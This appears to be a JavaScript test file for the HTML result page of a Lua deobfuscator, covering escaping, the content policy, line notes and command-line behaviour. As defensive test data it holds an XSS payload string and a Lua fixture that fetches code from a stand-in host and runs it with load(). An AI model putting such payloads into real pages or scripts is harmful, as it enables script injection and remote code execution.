'use strict';
// --html: the page that shows a result. What it says, that nothing of a script can get out of its place in it, and where deob.js writes it.
const crypto = require('crypto');
const fs = require('fs');
const os = require('os');
const path = require('path');
const vm = require('vm');
const { spawnSync } = require('child_process');
const { generate } = require('./vmgen');
const { Suite } = require('./harness');
const { page } = require('../lib/page');
const { lex } = require('../lib/lang/parser');
const { tokens } = require('../lib/page/tokens');
const { outline } = require('../lib/page/outline');
const { html, htmlOf, attribute, cut } = require('../lib/page/text');
const { findingsOf } = require('../lib/inspect');
const { parseArguments, UsageError } = require('../lib/cli/arguments');
const { planFiles } = require('../lib/cli/plan');
const { withoutFindings } = require('../lib/cli/worker');

const suite = new Suite('page');
const equal = (label, got, expected) => suite.check(label, got === expected, `${JSON.stringify(got)}\n    expected ${JSON.stringify(expected)}`);
const bytes = text => Buffer.from(text, 'utf8').toString('latin1');

const ENTRY = {
  state: 'ok', version: '14.1', profile: 'fivem', dialect: 'cfx', virtualised: true, functions: 3, complete: 3, incomplete: 0, lines: 9, findings: [],
};
const pageOf = (source, entry = {}, name = 'a.lua') => page({ name, source, entry: { ...ENTRY, ...entry } });

const TEXTS = { lt: '<', gt: '>', quot: '"', '#39': '\'', amp: '&' };
const textOf = markup => markup.replace(/<[^>]*>/g, '').replace(/&(lt|gt|quot|#39|amp);/g, (_, name) => TEXTS[name]);
/** The lines of the source in a page: [{ nr, notes: [text], code: text }] */
const linesOf = result => {
  const main = result.slice(result.indexOf('<main'), result.indexOf('</main>'));
  return main.split('<div id=L').slice(1).map(part => {
    const markup = `<div id=L${part}`, notes = markup.match(/<p class="n [^]*?<\/p>/g) || [];
    return { nr: parseInt(part, 10), notes: notes.map(textOf), code: textOf(markup.replace(/<p class="n [^]*?<\/p>/g, '')) };
  });
};
/** All text of the element with the source, as a selection of everything has it */
const mainOf = result => textOf(/<main[^>]*>([^]*)<\/main>/.exec(result)[1].replace(/<p class="n [^]*?<\/p>/g, ''));

// ---- tokens ---------------------------------------------------------------------------------------------------------------------

function testTokens() {
  const show = (source, dialect) => tokens(source, dialect).filter(({ k }) => k !== 'space').map(({ k, p, e }) => `${k[0]}:${source.slice(p, e)}`).join(' ');
  for (const [source, expected, dialect] of [
    ['local a = 0x1p-3 + .5e+2 .. 1..2', 'k:local n:a s:= n:0x1p-3 s:+ n:.5e+2 s:.. n:1 s:.. n:2'],
    ['x = 0xe+1', 'n:x s:= n:0xe s:+ n:1'],
    ['a[b[[c]]] --[==[ ]] ]==] d', 'n:a s:[ n:b s:[[c]] s:] c:--[==[ ]] ]==] n:d'],
    ['#!/bin/lua\nx -- "y', 'c:#!/bin/lua n:x c:-- "y'],
    ['"a\\"b" \'\\\\\' "c\\\nd" "e\\z \n f" g', 's:"a\\"b" s:\'\\\\\' s:"c\\\nd" s:"e\\z \n f" n:g'],
    ['`a{b{"}"}}c{d}\\{` e', 's:`a{ n:b s:{ s:"}" s:} s:}c{ n:d s:}\\{` n:e', 'luau'],
    ['`a{b` c', 's:`a{b` n:c', 'cfx'],
    ['"open\nx = [[open\n', 's:"open n:x s:= s:[[open\n'],
    ['`\\u{48}ello {x} b`', 's:`\\u{48}ello { n:x s:} b`', 'luau'],
    ['a /* b /* c */ d */ e /* f', 'n:a c:/* b /* c */ d */ n:e c:/* f', 'cfx'],
    ['-- a\rb()', 'c:-- a n:b s:( s:)'],
    ['#![[x\nb', 'c:#![[x n:b'],
    ['a ~= b //= c <<= d ... $', 'n:a s:~= n:b s://= n:c s:<<= n:d s:... s:$'],
  ]) equal(`tokens of ${JSON.stringify(source)}`, show(source, dialect), expected);

  const both = '#!x\nlocal a = `\\u{7d}{b["}"]}` -- c\rf("\\z  \n x", [=[ ]] ]=]) /* d /* e */ */ g = 1..2 --[[ h ]] i ..= 0x1p-2';
  const begins = tokens(both, 'luau').filter(({ k }) => k !== 'space' && k !== 'comment').map(({ p }) => p);
  equal('tokens begin where those of the parser do', lex(both, { dialect: 'any' }).filter(({ p }) => p < both.length && !begins.includes(p)).length, 0);

  const parts = ['"', '\'', '`', '{', '}', '[[', ']]', '[=[', '--', '--[[', '\\', '\n', '\r\n', '\\z', ' ', 'if', 'a', '0x', '1.', '..', '=', '\xff', '\x00'];
  let seed = 7, wrong = 0;
  for (let round = 0; round < 3000; round++) {
    let source = '';
    for (let i = 0; i < 12; i++) source += parts[(seed = seed * 48271 % 2147483647) % parts.length];
    let at = 0;
    for (const { p, e } of tokens(source)) {
      if (p !== at || e <= p) wrong++;
      at = e;
    }
    if (at !== source.length) wrong++;
  }
  equal('tokens give back every character of any text', wrong, 0);
}

function testOutline() {
  const show = source => outline(source, tokens(source)).map(f => `${'>'.repeat(f.depth)}${f.name}${f.isCallback ? '*' : ''}`).join('; ');
  for (const [label, source, expected] of [
    ['declarations', 'function M.a:b() end local function f() end function g() end', 'M.a:b; f; g'],
    ['assignments', 'f = function() end local a, g = function() end M.x["y z"] = function() end t = { key = function() end, ["k"] = function() end }',
      'f; M.x["y z"]; key; ["k"]'],
    ['callbacks', 'event:Connect(function() end) RegisterNetEvent("bank:pay", function() end) game:GetService("X").Added:Connect(function() end)',
      'event:Connect*; RegisterNetEvent "bank:pay"*; Added:Connect*'],
    ['no name', '(function() local function inner() end end)() pcall(function() local function other() end end)', 'inner; other'],
    ['nesting',
      'function a() if x then local function b() for i = 1, 2 do end end end while y do end repeat until z function c() end end function d() end', 'a; >b; >c; d'],
    ['the if of Luau has no end',
      'function a() local x = if p then if q then 1 else 2 elseif r then 3 else if s then 4 else 5 if x then y() end end function b() end', 'a; b'],
    ['a factory', 'function make() return function() end end', 'make; >return function*'],
    ['a call says nothing about the functions inside of its callback',
      'on("x", function() local f = c or function() end return function() g(function() end) return c and function() end end end)',
      'on "x"*; >return function*; >>g*'],
    ['and a table nothing about those inside of its functions', 't = { key = function() local a, b = function() end end }', 'key'],
    ['the title of a menu entry', 'add({ callback = function() local t = { name = "no" } name = "no" end, name = "Buy" })', 'callback "Buy"'],
    ['words in comments and strings', 'function a() --[[ end ]] x = "end" end function b() end', 'a; b'],
    ['an end that is missing', 'function a() function b() end', 'a; >b'],
    ['names of JavaScript objects', 'function constructor() end __proto__ = function() end', 'constructor; __proto__'],
  ]) equal(`outline: ${label}`, show(source), expected);
  const deep = `${'function a() '.repeat(20000)}${'end '.repeat(20000)}`, result = pageOf(deep);
  suite.check('deep nesting neither ends the program nor the browser', !/(?:<li>[^]{0,80}?<ul>){20}/.test(result) && result.split('<ul>').length < 50);
}

// ---- hostile text -----------------------------------------------------------------------------------------------------------------

function testText() {
  equal('markup', html('<a href="x">&\''), '&lt;a href=&quot;x&quot;&gt;&amp;&#39;');
  equal('UTF-8 is decoded', html(bytes('za\u017c\u00f3\u0142\u0107 \u{1f600} \u6f22')), 'za\u017c\u00f3\u0142\u0107 \u{1f600} \u6f22');
  const mark = text => `<i class=x>${text}</i>`;
  equal('other bytes are named', html('a\xe9b\xc3'), `a${mark('\\xE9')}b${mark('\\xC3')}`);
  equal('neither too long forms nor surrogates are UTF-8', textOf(html('\xc0\xbc\xed\xa0\x80')), '\\xC0\\xBC\\xED\\xA0\\x80');
  equal('controls', html('\x00\x1b\r\t\n\x7f'), `${mark('\\x00')}${mark('\\x1B')}${mark('\\x0D')}\t\n${mark('\\x7F')}`);
  for (const code of [0x202a, 0x202e, 0x2066, 0x2069, 0x200b, 0x200d, 0x200f, 0x2060, 0xfeff, 0xad, 0x2028, 0x3164, 0x85, 0xa0, 0xe0041]) {
    const c = String.fromCodePoint(code), name = `U+${code.toString(16).toUpperCase().padStart(4, '0')}`;
    equal(`${name} can be seen`, `${html(bytes(c))} ${htmlOf(c)} ${attribute(c)}`, `${mark(name)} ${mark(name)} [${name}]`);
  }
  equal('accents beyond the third are named',
    html(bytes(`a${'\u0310'.repeat(5)}b\u0301`)), `a${'\u0310'.repeat(3)}${mark('U+0310').repeat(2)}b\u0301`);
  equal('a selector stays where it does something', html(bytes('\u2764\ufe0f 1\ufe0f\u20e3')), '\u2764\ufe0f 1\ufe0f\u20e3');
  for (const text of ['ad\ufe0fmin', '1\ufe0f', '\u{1f600}\ufe0f', '\u2764\ufe0f\ufe0f', '\ufe0f']) {
    const shown = html(bytes(text));
    suite.check(`a selector that does nothing can be seen: ${JSON.stringify(text)}`, shown.includes(mark('U+FE0F')), shown);
  }
  equal('words from right to left do not move what is between them', html(bytes('//\u05d0.1.2.\u05d1/x \u05d0\u05d1 \u05d2')),
    '//<bdi>\u05d0</bdi>.1.2.<bdi>\u05d1</bdi>/x <bdi>\u05d0\u05d1 \u05d2</bdi>');
  equal('a long text of other letters', textOf(html(bytes('\u0142'.repeat(500000)))).length, 500000);
  equal('a cut leaves no half character', cut(bytes('ab\u0142\u0142'), 5), bytes('ab\u0142...'));
}

const EVIL = '</script></style></title></main>--><script>alert(1)</script><!--<img src=x onerror=alert(1)>"\' onclick=alert(1) &lt;';

function testHostile() {
  const quoted = JSON.stringify(EVIL);
  const source = [`local x = ${quoted} -- ${EVIL}`, 'function t.f() end', `t[${quoted}] = function() end`, `on(${quoted}, function() end)`,
    `[=[${EVIL}`, `${EVIL}]=]`, EVIL].join('\n');
  const findings = ['code', 'address', 'data', EVIL].map((what, i) => ({ what, name: EVIL, line: i + 1, text: EVIL, from: EVIL }));
  const entry = {
    state: 'incomplete', version: EVIL, profile: EVIL, complete: 2, incomplete: 1, findings, problem: EVIL, repaired: EVIL,
    conversation: [EVIL], removed: [{ what: EVIL, count: 2 }], inside: [{ error: EVIL }], unreached: EVIL,
    verify: { kind: 'different', verdict: EVIL, differences: [{ type: EVIL, original: EVIL, output: EVIL }] },
  };
  const result = pageOf(source, entry, `${EVIL}\u202e.lua`);
  const bare = result.replace(/<style>[^]*?<\/style>|<script>[^]*?<\/script>/g, '');
  const names = new Set(bare.match(/<\/?[a-z!][^\s>]*/gi).map(tag => tag.replace(/<\/?/, '').toLowerCase()));
  const own = '!doctype html head meta title body a header h1 dl div dt dd details summary ul li code section h2 p span b svg path button kbd nav label '
    + 'input main i';
  equal('only elements of the page', [...names].filter(name => !own.split(' ').includes(name)).join(), '');
  equal('one script, one style', ['<script', '</script', '<style', '</style'].map(tag => result.toLowerCase().split(tag).length - 1).join(), '1,1,1,1');
  suite.check('no handlers, styles, addresses or images', !/<[^>]*\s(?:on\w+|style|src|srcset|action)\s*=/i.test(bare.replace(/"[^"]*"/g, '""')));
  const targets = new Set(result.match(/href=[^\s>]+/g).map(target => target.replace(/\d+/, '1')));
  equal('links stay in the page', [...targets].sort().join(' '), 'href=#L1 href=#code href=#top');
  suite.check('no direction marks', !/[\u202a-\u202e\u2066-\u2069]/.test(result));
  equal('and the text is still there', linesOf(result).map(line => line.code).join(''), `${source}\n`);
}

function testPolicy() {
  const result = pageOf('print("x")\n'), policy = /http-equiv=Content-Security-Policy content="([^"]+)"/.exec(result)[1];
  const hash = text => `'sha256-${crypto.createHash('sha256').update(text).digest('base64')}'`;
  suite.check('nothing is allowed by default', policy.startsWith('default-src \'none\';'), policy);
  for (const kind of ['style', 'script']) {
    const text = new RegExp(`<${kind}>([^]*?)</${kind}>`).exec(result)[1];
    suite.check(`the hash of the ${kind}`, policy.includes(`${kind}-src ${hash(text)};`), policy);
  }
  suite.check('the policy comes before everything it is about', result.indexOf('Content-Security-Policy') < result.indexOf('<title>'));
  suite.check('no addresses of others', !/https?:|\burl\(|@import/.test(result));
  equal('the same input gives the same page', pageOf('print("x")\n'), result);
}

// ---- content --------------------------------------------------------------------------------------------------------------------

function testLines() {
  const source = 'local a = 1\n\nPerformHttpRequest("https://a.example/x", function(s, body)\n\tload(body)()\nend)\nlocal function f()\n'
    + '  -- devirtualizer: no value\n  error("devirtualizer: no value")\nend\nprint("error(\'devirtualizer: x\')")\n';
  const findings = findingsOf(source).map(f => (f.what === 'code' ? { ...f, from: 'https://a.example/x' } : f));
  const result = pageOf(source, { findings }), lines = linesOf(result);
  equal('every line has an anchor and a number', lines.map(({ nr }) => nr).join(), '1,2,3,4,5,6,7,8,9,10');
  suite.check('the number is not text', result.includes('<div id=L2 data-n=2>\n</div>'));
  equal('without the notes it is the source', lines.map(({ code }) => code).join(''), source);
  equal('notes stand at their lines', lines.flatMap(({ nr, notes }) => notes.map(note => `${nr} ${note}`)).join('; '),
    '3 web request PerformHttpRequest; 3 address https://a.example/x; 4 loads code load from https://a.example/x; 8 gap a part of the function is missing here');
  const head = result.slice(0, result.indexOf('</header>'));
  equal('the overview leads to them', head.match(/href=#L\d+/g).join(' '), 'href=#L4 href=#L3 href=#L3 href=#L8');
  suite.check('the outline leads to the functions', result.includes('<a href=#L6 data-e=9><span>f</span>'));

  const own = 'local s = "-- devirtualizer: x"\nerror("devirtualizer: x")\n';
  suite.check('an error that the script raises itself is no gap', !textOf(pageOf(own, { state: 'incomplete' })).includes('is missing here'));
  const long = 'local function f()\n  return 1\nend\n'.repeat(90);
  equal('nothing is between the groups of lines', mainOf(pageOf(long)), long);
  const numbers = { programs: '<u>', added: '<u>', findings: [{ what: 'web', name: 'x', line: '1><u>', text: '' }] };
  suite.check('numbers of the report are numbers', !pageOf('a()\n', numbers).includes('<u>'));

  equal('a source without a line break at its end', linesOf(pageOf('a()\nb()')).map(({ nr, code }) => `${nr}${code}`).join(''), '1a()\n2b()\n');
  suite.check('an empty source', pageOf('').includes('<dd>0 lines</dd>') && !linesOf(pageOf('')).length);
  suite.check('a kind that is new gets a note as well', textOf(pageOf('a()\n', { findings: [{ what: 'moon', name: 'a', line: 1, text: 'a()' }] })).includes('moon a'));
  suite.check('a list that is empty is no proof', /Nothing was found[^<]+never complete/.test(pageOf('a()\n')));
  suite.check('a list that is missing is not empty', pageOf('a()\n', { findings: undefined, problem: 'why' }).includes('could not be listed'));
  suite.check('a program that was not reached was not searched', pageOf('-- x\n', { unreached: 'why', state: 'incomplete' }).includes('was not reached'));
}

function testSize() {
  const block = 'local function add(first, second)\n  if first > 10 then\n    print("sum", first + second)\n  end\n  return first + second\nend\n\n';
  const source = block.repeat(5000), started = Date.now(), result = pageOf(source), ms = Date.now() - started;
  suite.check('35,000 lines: size', result.length < 6 * source.length, `${(result.length / source.length).toFixed(1)} times the source`);
  suite.check('35,000 lines: time', ms < 3000, `${ms} ms`);
  suite.check('groups of lines have the height they will have', /class="g h150"/.test(result) && result.includes('.h150{contain-intrinsic-block-size:auto 150rem}'));
  const long = `local s = "${'x'.repeat(300000)}"\nlocal t = { ${'"a\\"b", '.repeat(30000)} }\n`;
  equal('long lines get a box that scrolls', pageOf(long).split('<div tabindex=0>').length, 3);
}

const NOTE = 'the text of a note', TITLE = 'a text outside of the source';

/** A range of a selection that contains these texts */
const rangeOf = texts => ({
  commonAncestorContainer: texts,
  cloneContents() {
    const left = [...texts];
    return {
      querySelectorAll: () => left.filter(text => text === NOTE).map(() => ({ remove: () => left.splice(left.indexOf(NOTE), 1) })),
      get textContent() { return left.join(''); },
    };
  },
});

/**
 * browser.js with as much of a browser as it needs to start. list: of the functions; copy(...ranges): what it does when their texts are copied;
 * click(from, to): where it goes when the button is pressed and released at these places of line 7, whose number is 80 pixels wide
 */
function inBrowser(list) {
  const listeners = {}, outline = { open: true }, location = { hash: '', replace: hash => { location.hash = hash; } };
  let selected = [];
  const element = {
    addEventListener: (type, listener) => { listeners[type] = listener; }, querySelectorAll: () => [], getBoundingClientRect: () => ({ top: 1 }),
    classList: { add() {} }, contains: texts => !texts.includes(TITLE), firstElementChild: outline, querySelector: () => list,
  };
  const filter = { ...element, value: 'b', addEventListener: (type, listener) => { listeners.filter = listener; } };
  const narrow = { matches: true, addEventListener: (type, listener) => { listeners.width = () => listener(narrow.matches = false); } };
  vm.runInNewContext(fs.readFileSync(path.join(__dirname, '../lib/page/browser.js'), 'utf8'), {
    document: { ...element, documentElement: element, getElementById: id => (id === 'filter' ? filter : { ...element }), querySelector: () => element },
    location, addEventListener() {}, matchMedia: () => narrow, getComputedStyle: () => ({ width: '80px' }),
    getSelection: () => ({ rangeCount: selected.length, getRangeAt: i => selected[i] }),
  });
  const copy = (...ranges) => {
    const done = [];
    selected = ranges.map(rangeOf);
    listeners.copy({ clipboardData: { setData: (type, text) => done.push(type, text) }, preventDefault: () => done.push('done') });
    return done.join('|');
  };
  const click = (from, to = from) => {
    const at = offsetX => ({ target: { closest: () => null, matches: () => true, dataset: { n: '7' } }, offsetX });
    location.hash = '';
    listeners.mousedown(at(from));
    listeners.click(at(to));
    return location.hash;
  };
  return { listeners, outline, copy, click };
}

function testBrowser() {
  let isInPage = true, moves = 0;
  const items = ['a', 'b', 'c'].map(name => ({
    firstElementChild: { textContent: name }, querySelector: () => null, isHidden: false,
    get hidden() { return this.isHidden; },
    set hidden(value) {
      this.isHidden = value;
      if (isInPage) moves++;
    },
  }));
  const list = { remove() { isInPage = false; }, querySelectorAll: () => items, parentElement: { append() { isInPage = true; } } };
  const { listeners, outline, copy, click } = inBrowser(list);
  listeners.filter();
  equal('the filter', items.map(({ hidden }) => hidden).join(), 'true,false,true');
  suite.check('changes the list while it is not in the page', isInPage && moves === 0);
  equal('copied code has no notes', copy([NOTE, 'a()\n', NOTE, 'b()\n']), 'text/plain|a()\nb()\n|done');
  equal('every range of a selection is copied', copy(['a()\n'], ['b()\n', NOTE, 'c()\n'], ['d()']), 'text/plain|a()\nb()\nc()\nd()|done');
  equal('without a selection the clipboard keeps what it has', `${copy([''])}${copy()}`, '');
  equal('a selection of more than the source is up to the browser', copy(['a()\n'], [TITLE, 'b()\n']), '');
  equal('a click on a number leads to its line', click(79), '#L7');
  equal('one on the code does not, and neither does selecting it from its end or its beginning', click(81) + click(400, 79) + click(79, 400), '');
  suite.check('the outline is closed in a narrow window', !outline.open);
  listeners.width();
  suite.check('and opens when the window becomes wide', outline.open);
  suite.check('a line paints nothing over other lines', /\.g > div \{[^}]*overflow: clip/.test(pageOf('')));
  suite.check('marks and the line of the address need no background, which paper and contrast themes do not have',
    /@media print, \(forced-colors: active\) \{[^@]*\.x \{[^}]*background: none; outline: 1px [^@]*:target \{ outline: 2px /.test(pageOf('')));
}

/** Every text colour of page.css on every ground that it can stand on: at least 4.5 to 1. */
function testContrast() {
  const css = fs.readFileSync(path.join(__dirname, '../lib/page/page.css'), 'utf8');
  const colours = text => Object.fromEntries([...text.matchAll(/--([\w-]+): (#[\da-f]{6});/g)].map(([, name, value]) => [name, value]));
  const [light, dark] = css.split('@media screen and (prefers-color-scheme: dark)').map(part => colours(part.slice(0, part.indexOf('* {') > 0 ? part.indexOf('* {') : undefined)));
  const channel = value => (value <= 0.04045 ? value / 12.92 : ((value + 0.055) / 1.055) ** 2.4);
  const luminance = colour => [1, 3, 5].reduce((sum, at, i) => sum + [0.2126, 0.7152, 0.0722][i] * channel(parseInt(colour.slice(at, at + 2), 16) / 255), 0);
  const contrast = (a, b) => {
    const [low, high] = [luminance(a), luminance(b)].sort((x, y) => x - y);
    return (high + 0.05) / (low + 0.05);
  };
  const code = ['ink', 'muted', 'keyword', 'string', 'number', 'function'], tones = ['run', 'net', 'own', 'gap'];
  const pairs = [...code, ...tones, 'link'].flatMap(text => ['ground', 'sheet', 'stripe', 'hit'].map(ground => [text, ground]));
  for (const tone of tones) for (const text of [...code, tone, 'link']) pairs.push([text, `${tone}-tint`]);
  for (const [theme, set] of [['light', light], ['dark', dark]]) {
    const weak = pairs.map(([text, ground]) => [`${text} on ${ground}`, contrast(set[text], set[ground])]).filter(([, ratio]) => !(ratio >= 4.5));
    suite.check(`contrast in the ${theme} theme`, weak.length === 0, weak.map(([pair, ratio]) => `${pair} ${ratio.toFixed(2)}`).join(', '));
    suite.check(`borders of controls in the ${theme} theme`, contrast(set.control, set.ground) >= 3 && contrast(set.control, set.sheet) >= 3);
  }
}

// ---- command line -----------------------------------------------------------------------------------------------------------------

const usageError = work => {
  try {
    work();
  } catch (error) {
    if (error instanceof UsageError) return error.message;
    throw error;
  }
  return 'no error';
};

function testPlan(dir) {
  const at = name => path.join(dir, name);
  for (const name of ['p/a.lua', 'p/a.txt', 'q/b.lua', 'q/b.deob.html', 'q/c.html']) {
    fs.mkdirSync(path.dirname(at(name)), { recursive: true });
    fs.writeFileSync(at(name), '');
  }
  const plan = (inputs, out = null, withPages = true) => planFiles(inputs.map(at), out === null ? null : at(out), withPages)
    .map(({ output, page: file }) => [output, file].map(f => (f ? path.relative(dir, f).replace(/\\/g, '/') : f)).join(' ')).join('; ');
  equal('the page is beside the result', plan(['p/a.lua']), 'p/a.deob.lua p/a.deob.html');
  equal('without the option there is none', plan(['p/a.lua'], null, false), 'p/a.deob.lua ');
  equal('the page of --out', `${plan(['p/a.lua'], 'x.lua')}; ${plan(['p/a.lua'], 'x.y/result')}`, 'x.lua x.html; x.y/result x.y/result.html');
  equal('no two pages share a file', plan(['p'], 'x'), 'x/a.lua x/a.html; x/a-2.lua x/a-2.html');
  suite.check('--out is a page itself', /^--out names the file for the source/.test(usageError(() => plan(['p/a.lua'], 'x.html'))));
  equal('without the option that is a name like others', plan(['p/a.lua'], 'x.html', false), 'x.html ');
  for (const [inputs, out] of [[['q/b.lua', 'q/b.deob.html'], null], [['q/c.html'], 'q/c.lua']]) {
    const message = usageError(() => plan(inputs, out));
    suite.check(`a page overwrites no script: ${inputs}`, /^the page would overwrite the script/.test(message), message);
  }
  suite.check('--html and --inspect', /^--inspect writes no result/.test(usageError(() => parseArguments(['a.lua', '--html', '--inspect']))));
}

function testProgram(dir) {
  const source = 'PerformHttpRequest("https://a.example/x", function(status, body)\n  if status == 200 then load(body)() end\nend)\n';
  fs.writeFileSync(path.join(dir, 'shop.lua'), generate(source, { seed: 3, style: 'v14', host: 'fivem' }), 'latin1');
  const read = name => fs.readFileSync(path.join(dir, name), 'utf8');
  // isInside: the hook is for the process that works on the script
  const deob = (args, hook = '', isInside = false) => {
    fs.writeFileSync(path.join(dir, 'hook.js'), hook);
    const hooked = ['--require', path.join(dir, 'hook.js')], program = [path.join(__dirname, '../deob.js'), 'shop.lua', '--report', 'r.json'];
    const run = spawnSync(process.execPath, [...(isInside ? [] : hooked), ...program, ...args], {
      encoding: 'utf8', cwd: dir, env: { ...process.env, ...(isInside && { NODE_OPTIONS: `--require "${hooked[1].replace(/\\/g, '/')}"` }) },
    });
    return { text: run.stdout.replace(/ +[\d.]+ s /, ' '), code: run.status, errors: run.stderr, entry: JSON.parse(read('r.json'))[0] };
  };
  const plain = deob([]), result = deob(['--html']);
  equal('the console says the same as without the page', result.text + result.errors, plain.text + plain.errors);
  suite.check('the report without the page', !('page' in plain.entry) && !('findings' in plain.entry));
  equal('the report names it', `${result.entry.page} ${result.entry.findings.map(f => f.what)}`, 'shop.deob.html code,web,address');
  equal('the page shows the result', linesOf(read('shop.deob.html')).map(({ code }) => code).join(''), read('shop.deob.lua'));

  // a comparison that finds a difference puts a line in front of the result
  const verify = JSON.stringify(path.join(__dirname, '../lib/cli/verify'));
  const moved = deob(['--html', '--verify'], `require(${verify}).compareBehaviour = async () => ({ kind: 'different', verdict: 'one', differences: [] });`);
  const lines = linesOf(read('shop.deob.html')), written = read('shop.deob.lua').split('\n');
  suite.check('the warning is on the page as well', written[0].startsWith('-- WARNING') && lines[0].code === `${written[0]}\n`, lines[0].code);
  equal('places move with their lines', moved.entry.findings.map(f => f.line).join(), result.entry.findings.map(f => f.line + 1).join());
  equal('and the number of lines is still right', `${moved.entry.lines}`, `${read('shop.deob.lua').trimEnd().split('\n').length}`);
  const isRight = ({ line, name }) => lines[line - 1].notes.length > 0 && written[line - 1].includes(name);
  suite.check('and so do the notes', moved.entry.findings.every(isRight), JSON.stringify(lines));

  fs.rmSync(path.join(dir, 'shop.deob.html'));
  const broken = deob(['--html', '--quiet'], `require(${JSON.stringify(path.join(__dirname, '../lib/page'))}).page = () => { throw new Error('a bug'); };`);
  equal('a bug in the page costs only the page', `${broken.code} ${broken.entry.output} ${broken.entry.page}`, '1 shop.deob.lua null');
  suite.check('--quiet does not hide that there is none', broken.text.includes('the page could not be made'), broken.text);
  suite.check('and the report says so', broken.entry.problem.startsWith('the page could not be made: internal error: a bug'), broken.entry.problem);
  suite.check('nothing is written in its place', !fs.existsSync(path.join(dir, 'shop.deob.html')));
  fs.mkdirSync(path.join(dir, 'shop.deob.html'));
  const refused = deob(['--html']);
  equal('a page that cannot be written costs only the page', `${refused.code} ${refused.entry.output} ${refused.entry.page}`, '1 shop.deob.lua null');
  suite.check('and is no bug', /page could not be made: EISDIR/.test(refused.entry.problem) && !refused.entry.stack, refused.entry.problem);
  fs.rmdirSync(path.join(dir, 'shop.deob.html'));

  const inspect = JSON.stringify(path.join(__dirname, '../lib/inspect'));
  const unlisted = deob(['--html', '--no-sandbox'], `require(${inspect}).findingsOf = () => { throw new Error('a bug'); };`, true);
  equal('a bug in the search keeps the rest', `${unlisted.code} ${unlisted.entry.output} ${unlisted.entry.page}`, '0 shop.deob.lua shop.deob.html');
  suite.check('and names what is missing', /could not be listed: internal error: a bug/.test(unlisted.entry.problem), unlisted.entry.problem);
  const kept = withoutFindings({ source: 'x', report: { problem: 'late', lines: 1 } }, { message: 'a bug' });
  equal('a bug in the search costs only the list', JSON.stringify(kept),
    '{"source":"x","report":{"problem":"late; the places where the script reaches outside could not be listed: a bug","lines":1}}');
}

testTokens();
testOutline();
testText();
testHostile();
testPolicy();
testLines();
testSize();
testBrowser();
testContrast();
const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'deobf-page-'));
try {
  testPlan(dir);
  testProgram(dir);
} finally {
  fs.rmSync(dir, { recursive: true, force: true });
}
suite.finish(20);
